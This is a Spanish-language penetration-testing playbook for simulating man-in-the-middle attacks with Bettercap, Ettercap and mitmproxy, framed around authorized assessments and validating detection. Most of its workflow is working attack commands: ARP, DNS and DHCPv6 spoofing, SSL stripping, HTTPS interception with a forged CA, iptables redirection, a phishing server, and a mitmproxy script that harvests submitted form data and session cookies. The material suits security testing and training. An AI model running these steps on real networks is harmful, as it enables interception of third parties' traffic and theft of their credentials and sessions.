---
name: simulacion-de-ataque-man-in-the-middle
description: 'Simula ataques man-in-the-middle utilizando Ettercap, mitmproxy y Bettercap
  en entornos autorizados para interceptar, analizar y modificar tráfico de red con el fin
  de probar la aplicación de cifrado, validación de certificados y capacidades de detección.

  '
domain: ciberseguridad
subdomain: seguridad-de-redes
tags:
- seguridad-de-redes
- mitm
- bettercap
- ettercap
- mitmproxy
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
- PR.DS-02
mitre_attack:
- T1557.001
- T1557.002
- T1040
---
# Simulación de Ataque Man-in-the-Middle

## Cuándo Usar

- Probar si las aplicaciones validan correctamente los certificados TLS y encriptan comunicaciones
- Demostrar el riesgo de protocolos en claro (HTTP, FTP, Telnet, SMTP) ante stakeholders organizacionales
- Validar que HSTS, pinado de certificados y otras medidas anti-MITM se implementen correctamente
- Evaluar capacidades de detección de redes frente a ataques de spoofing ARP, DHCP y DNS
- Capacitar equipos de respuesta a incidentes para identificar e intervenir ante indicadores de MITM

**No usar** en redes producidas sin autorización escrita previa y plan de rollback, contra sistemas que no poseas o no tengas permiso para probar, ni para interceptar comunicaciones de terceros involucrados.

## Requisitos Previos

- Autorización escrita especificando objetivos dentro del alcance y técnicas MITM aprobadas
- Bettercap 2.x, Ettercap y mitmproxy instalados en la máquina atacante
- Acceso a nivel de capa 2 al mismo segmento de red que las máquinas objetivo
- Certificado CA personalizado para pruebas de interceptación TLS (generado específicamente para la evaluación)
- Wireshark o tshark para capturar y verificar el tráfico interceptado
- Entorno de laboratorio aislado o ventana de prueba en producción con procedimientos de rollback

## Flujo de Trabajo

### Paso 1: Configuración del Entorno de Ataque

```bash
# Enable IP forwarding
sudo sysctl -w net.ipv4.ip_forward=1
sudo sysctl -w net.ipv6.conf.all.forwarding=1

# Disable ICMP redirects
sudo sysctl -w net.ipv4.conf.all.send_redirects=0

# Generate a CA certificate for TLS interception
openssl genrsa -out mitm-ca.key 4096
openssl req -new -x509 -days 30 -key mitm-ca.key -out mitm-ca.crt \
  -subj "/CN=MITM Test CA/O=Security Assessment/C=US"

# Discover hosts on the target network
sudo bettercap -iface eth0 -eval "net.probe on; sleep 10; net.show; quit"
```

### Paso 2: Ejecutar MITM basado en ARP con Bettercap

```bash
# Start Bettercap with interactive mode
sudo bettercap -iface eth0

# Enable network probing to discover hosts
> net.probe on

# Display discovered hosts
> net.show

# Set target (victim: 192.168.1.50, gateway: 192.168.1.1)
> set arp.spoof.targets 192.168.1.50
> set arp.spoof.fullduplex true

# Start ARP spoofing
> arp.spoof on

# Enable HTTP proxy for traffic inspection
> set http.proxy.sslstrip true
> http.proxy on

# Enable HTTPS proxy with certificate interception
> set https.proxy.certificate mitm-ca.crt
> set https.proxy.key mitm-ca.key
> https.proxy on

# Enable DNS spoofing for specific domains
> set dns.spoof.domains example.com,*.example.com
> set dns.spoof.address 192.168.1.99
> dns.spoof on

# Enable credential sniffer
> set net.sniff.verbose true
> set net.sniff.filter "tcp port 80 or tcp port 21 or tcp port 110"
> net.sniff on
```

### Paso 3: Interceptar tráfico HTTP/HTTPS con mitmproxy

```bash
# Start mitmproxy as transparent proxy
sudo mitmproxy --mode transparent --set confdir=~/.mitmproxy \
  --set ssl_insecure=true -w mitm_capture.flow

# Configure iptables to redirect traffic through mitmproxy
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-port 8080
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080

# Use mitmproxy scripting for automated credential extraction
cat > extract_creds.py << 'PYEOF'
"""mitmproxy script to extract credentials from intercepted traffic."""
from mitmproxy import http
import json

def request(flow: http.HTTPFlow):
    if flow.request.method == "POST":
        content_type = flow.request.headers.get("content-type", "")
        if "form" in content_type or "json" in content_type:
            with open("captured_forms.log", "a") as f:
                f.write(f"URL: {flow.request.pretty_url}\n")
                f.write(f"Data: {flow.request.get_text()}\n")
                f.write("---\n")

def response(flow: http.HTTPFlow):
    # Log authentication cookies
    if "set-cookie" in flow.response.headers:
        with open("captured_cookies.log", "a") as f:
            f.write(f"URL: {flow.request.pretty_url}\n")
            f.write(f"Cookie: {flow.response.headers['set-cookie']}\n")
            f.write("---\n")
PYEOF

sudo mitmproxy --mode transparent -s extract_creds.py -w mitm_capture.flow
```

### Paso 4: Realizar Spoofing DNS y ataques DHCP

```bash
# DNS spoofing with Ettercap
sudo tee /etc/ettercap/etter.dns << 'EOF'
# Redirect target domain to attacker's web server
example.com      A   192.168.1.99
*.example.com    A   192.168.1.99
www.example.com  A   192.168.1.99
EOF

sudo ettercap -T -q -i eth0 -M arp:remote -P dns_spoof /192.168.1.50// /192.168.1.1//

# DHCP spoofing with Bettercap (offer rogue DHCP with attacker as gateway)
sudo bettercap -iface eth0
> set dhcp6.spoof.domains example.com
> dhcp6.spoof on

# Set up a phishing page on the attacker machine
sudo python3 -m http.server 80 --directory /var/www/phishing/
```

### Paso 5: Validar Detección y Probar Controles

```bash
# Verify certificate pinning is working on the target application
# If the app rejects the MITM CA, certificate pinning is effective
# Check the target machine for certificate errors

# Test HSTS enforcement
# If browser refuses HTTP connection after initial HTTPS, HSTS is working
curl -v -k -L http://example.com 2>&1 | grep -i "strict-transport-security"

# Verify IDS detection of ARP spoofing
# Check Snort/Suricata alerts for ARP anomalies
grep -i "arp" /var/log/snort/alert_fast.txt

# Check if switch detected the attack (DAI logs)
# On Cisco switch: show ip arp inspection log

# Test network monitoring tools
# Verify that Zeek generated appropriate notices
cat /opt/zeek/logs/current/notice.log | zeek-cut note msg

# Capture evidence of successful/failed interception
tshark -i eth0 -f "host 192.168.1.50" -w mitm_evidence.pcapng -a duration:300
```

### Paso 6: Limpiar y Documentar Resultados

```bash
# Stop all MITM attacks
# In Bettercap:
> arp.spoof off
> http.proxy off
> https.proxy off
> dns.spoof off
> quit

# Restore IP forwarding
sudo sysctl -w net.ipv4.ip_forward=0

# Remove iptables rules
sudo iptables -t nat -F PREROUTING

# Verify ARP tables are restored on target hosts
# The target should re-learn correct MAC addresses via normal ARP

# Force ARP cache refresh (from target machine)
# arp -d 192.168.1.1 && ping -c 1 192.168.1.1

# Remove test CA certificate from any systems where it was installed
# Remove capture files containing sensitive data per engagement agreement

# Generate documentation
echo "MITM Simulation completed at $(date)" >> mitm_report.txt
sha256sum mitm_capture.flow mitm_evidence.pcapng >> mitm_report.txt
```

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **Man-in-the-Middle (MITM)** | Ataque en el que el adversario intercepta secretamente y potencialmente altera la comunicación entre dos partes que creen estar comunicándose directamente |
| **SSL Stripping** | Ataque de degradación que convierte conexiones HTTPS a HTTP al interceptar la solicitud inicial HTTP antes del upgrade TLS, bypassando cifrado |
| **HSTS (HTTP Strict Transport Security)** | Política de seguridad del navegador que fuerza conexiones HTTPS y previene el SSL stripping al cachear la necesidad de conexiones encriptadas |
| **Certificate Pinning** | Control de seguridad de aplicación que valida certificados del servidor contra un conjunto preconfigurado de certificados confiables, detectando certificados proxy MITM |
| **ARP Cache Poisoning** | Técnica de ataque de capa 2 que corrompe la caché ARP de máquinas objetivo para redirigir el tráfico a través de la máquina del atacante |
| **Transparent Proxy** | Proxy que intercepta tráfico sin requerir configuración en cliente, típicamente usando reglas iptables REDIRECT para capturar tráfico destinado a puertos estándar |

## Herramientas y Sistemas

- **Bettercap 2.x**: Swiss-army knife para ataques de red soportando spoofing ARP/DNS/DHCP, proxy HTTP/HTTPS y sniffer de credenciales con arquitectura modular
- **mitmproxy**: Proxy interactivo TLS-capable para interceptar, inspeccionar y modificar tráfico HTTP/HTTPS con soporte de scripting en Python
- **Ettercap**: Herramienta MITM legada que soporta spoofing ARP, DNS y manipulación de tráfico mediante plugins
- **sslstrip**: Herramienta que implementa ataques SSL stripping proxyando redirecciones HTTP→HTTPS y sirviendo versiones HTTP desgradadas
- **Wireshark**: Analizador de paquetes para verificar interceptación de tráfico y capturar evidencia de intentos exitosos o fallidos de MITM

## Escenarios Comunes

### Escenario: Prueba de Enfoque HTTPS en una Aplicación Web Interna

**Contexto**: Un equipo de desarrollo afirma que su aplicación web interna fuerza HTTPS con HSTS y pinado de certificados. El equipo de seguridad necesita verificar estos controles durante una evaluación autorizada. La aplicación se ejecuta en 10.10.20.50 y es accedida por estaciones de trabajo en la VLAN 10.10.1.0/24.

**Enfoque**:
1. Configurar Bettercap en la misma VLAN y realizar spoofing ARP sobre una estación de prueba (10.10.1.100)
2. Habilitar SSL stripping mediante el proxy HTTP de Bettercap para probar si la aplicación puede ser degradada a HTTP
3. Habilitar interceptación HTTPS con un certificado CA de prueba para evaluar validación de certificados
4. Intentar acceder a la aplicación desde la estación de prueba y observar si el navegador o aplicación rechaza la conexión
5. Verificar que los headers HSTS estén presentes y tengan valores adecuados de max-age
6. Documentar que el cliente grueso no implementa pinado de certificados (acepta el CA MITM) mientras que el navegador web lo rechaza debido a preload de HSTS
7. Recomendar la implementación de pinado de certificados en la aplicación cliente grueso

**Pitfalls**:
- Olvidar habilitar IP forwarding, causando un denegamiento de servicio en lugar de interceptación transparente
- Probar SSL stripping sobre una aplicación con HSTS preload en el navegador y concluir que HSTS funciona, cuando una instancia de navegador fresca podría ser vulnerable
- No limpiar el spoofing ARP tras las pruebas, causando problemas intermitentes de conectividad para la víctima
- Ejecutar mitmproxy sin la bandera de modo transparente, requiriendo configuración manual del proxy que modifica las condiciones de prueba